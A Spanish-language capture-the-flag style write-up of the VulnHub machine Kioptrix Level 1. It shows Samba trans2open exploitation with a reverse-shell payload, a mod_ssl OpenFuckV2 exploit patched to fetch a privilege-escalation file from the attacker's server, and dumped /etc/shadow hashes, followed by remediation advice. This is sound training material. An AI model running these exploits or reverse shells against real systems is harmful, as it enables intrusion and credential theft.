# Kioptrix Level 1 — Write-up

**Plataforma:** VulnHub  
**Dificultad:** Principiante  
**SO objetivo:** Red Hat Linux 7.2 (kernel 2.4.7)  
**Acceso logrado:** ✅ root (uid=0)  
**CVE principal:** CVE-2003-0201 (Samba trans2open)  
**CVE secundario:** CVE-2002-0082 (mod_ssl OpenFuck)

---

## Resumen

Kioptrix Level 1 es una máquina clásica de práctica de pentesting. Se comprometió explotando una versión sin parche de Samba 2.2.1a mediante el exploit trans2open, que entrega shell directamente como root sin necesidad de escalada de privilegios posterior. Como vector adicional se identificó y explotó CVE-2002-0082 en mod_ssl 2.8.4.

---

## Entorno de lab

| Campo | Valor |
|-------|-------|
| IP víctima | `192.168.56.102` |
| IP atacante (Kali) | `192.168.56.101` |
| Red | Host-Only `192.168.56.0/24` (aislada, sin internet) |

---

## 1. Reconocimiento

### Descubrimiento del host

```bash
sudo nmap -sn 192.168.56.0/24
```

Se identificó la máquina víctima por su dirección MAC (prefijo DB:30:DC).

> ⚠️ Nota: `192.168.56.100` es el servidor DHCP interno de VirtualBox — no es un objetivo.

### Escaneo de puertos

```bash
# Paso 1: todos los puertos
sudo nmap -p- --min-rate 1000 -T4 192.168.56.102 -oN nmap-full.txt

# Paso 2: versiones en puertos abiertos
sudo nmap -sVC -p 22,80,111,139,443,32768 192.168.56.102 -oN nmap-deep.txt
```

**Resultados:**

| Puerto | Servicio | Versión |
|--------|----------|---------|
| 22/tcp | SSH | OpenSSH 2.9p2 |
| 80/tcp | HTTP | Apache 1.3.20 + mod_ssl 2.8.4 |
| 111/tcp | RPCbind | v2 |
| 139/tcp | NetBIOS/SMB | **Samba 2.2.1a** ← vector primario |
| 443/tcp | HTTPS | Apache 1.3.20 + **mod_ssl 2.8.4** ← vector secundario |
| 32768/tcp | RPC Status | — |

![nmap output](screenshots/nmap-deep.png)

---

## 2. Enumeración

Dos servicios destacaron de inmediato:

**Samba 2.2.1a** — versión sin soporte desde 2003, conocida por el exploit trans2open que provoca buffer overflow en la función `call_trans2open()`.

**mod_ssl 2.8.4 con SSLv2 habilitado** — vulnerable a heap overflow pre-autenticación (CVE-2002-0082). SSLv2 confirmado con:

```bash
nmap --script ssl-enum-ciphers -p 443 192.168.56.102
```

---

## 3. Explotación

### Vector primario: Samba CVE-2003-0201

La vulnerabilidad en `call_trans2open()` de Samba 2.2.x no valida el tamaño del buffer en transacciones SMB, permitiendo RCE como root (el servicio corría con privilegios de superusuario en esta configuración).

```bash
msfconsole
use exploit/linux/samba/trans2open
set RHOSTS 192.168.56.102
set LHOST 192.168.56.101
set PAYLOAD linux/x86/shell_reverse_tcp
run
```

```
[*] Started reverse TCP handler on 192.168.56.101:4444
[*] 192.168.56.102:139 - Trying return address 0xbffffffc...
[*] Command shell session 8 opened (192.168.56.101:4444 → 192.168.56.102:32797)

sessions -i 8
```

![shell root](screenshots/root-shell.png)

---

### Vector secundario: mod_ssl CVE-2002-0082 (OpenFuckV2)

mod_ssl 2.8.4 permite heap overflow durante el handshake SSLv2. Se usó el exploit comunitario `47080.c` (OpenFuckV2) en lugar del original `764.c` (que no compila en GCC moderno).

**Modificaciones necesarias al exploit público:**

1. El exploit original descargaba `ptrace-kmod.c` desde internet para escalar privilegios. Kioptrix no tiene salida a internet → se redirigió la descarga al servidor HTTP de Kali:

```bash
# Preparar archivo para servir
cp /usr/share/exploitdb/exploits/linux/local/3.c ~/ptrace-kmod.c
sudo python3 -m http.server 80

# Parchear URL en el exploit
sed -i 's|https://dl.packetstormsecurity.net/0304-exploits/ptrace-kmod.c|http://192.168.56.101/ptrace-kmod.c|g' ~/47080.c
```

2. La GPG key de Kali estaba rotada — fue necesario actualizar el keyring antes de instalar `libssl-dev`:

```bash
sudo wget https://archive.kali.org/archive-keyring.gpg \
  -O /usr/share/keyrings/kali-archive-keyring.gpg
sudo apt update && sudo apt install libssl-dev
gcc -o OpenFuck 47080.c -lcrypto
```

```bash
./OpenFuck 0x6b 192.168.56.102 443 -c 40
```

Este vector entrega shell inicial como `apache` (uid=48). La escalada via ptrace-kmod no fue necesaria al tener el vector Samba disponible.

---

## 4. Post-explotación

```bash
id
# uid=0(root) gid=0(root) groups=99(nobody)

whoami
# root

hostname
# kioptrix.level1

cat /etc/shadow
# root:$1$XROMcfDX$tF93GqnLHOJeGRHpaNyIs0:...
# john:$1$zL4.MR4t$26N4YpTGceBO0gTX6TAky1:...
# harold:$1$Xx6dZdOd$IMOGACl3r757dv17LZ9010:...
```

![shadow y hostname](screenshots/post-explotacion.png)

---

## 5. Remediación

| Hallazgo | Recomendación |
|----------|---------------|
| Samba 2.2.1a (CVE-2003-0201) | Actualizar a Samba ≥ 4.x; restringir puertos 139/445 por firewall |
| mod_ssl 2.8.4 (CVE-2002-0082) | Actualizar Apache/OpenSSL; deshabilitar SSLv2 y SSLv3; usar TLS 1.2+ |
| OpenSSH 2.9p2 | Actualizar; usar autenticación por clave |
| Red Hat 7.2 (EOL 2003) | Migrar a sistema operativo con soporte activo |

---

## Lecciones aprendidas

- Siempre verificar el host objetivo por MAC address, no solo IP — el DHCP de VirtualBox (`.100`) puede confundirse con la víctima
- Máquinas antiguas en VirtualBox requieren controlador IDE, no SATA (kernel 2.4.x no tiene drivers SATA)
- Los exploits públicos frecuentemente requieren modificaciones — documentar cada cambio es clave para el OSCP
- Tener más de un vector identificado antes de explotar da flexibilidad cuando uno falla

---

## Referencias

- [CVE-2003-0201](https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2003-0201) — Samba trans2open
- [CVE-2002-0082](https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2002-0082) — mod_ssl OpenFuck
- Exploit 47080 — OpenFuckV2 (exploitdb)
- Exploit 3 — Linux ptrace local root (exploitdb)
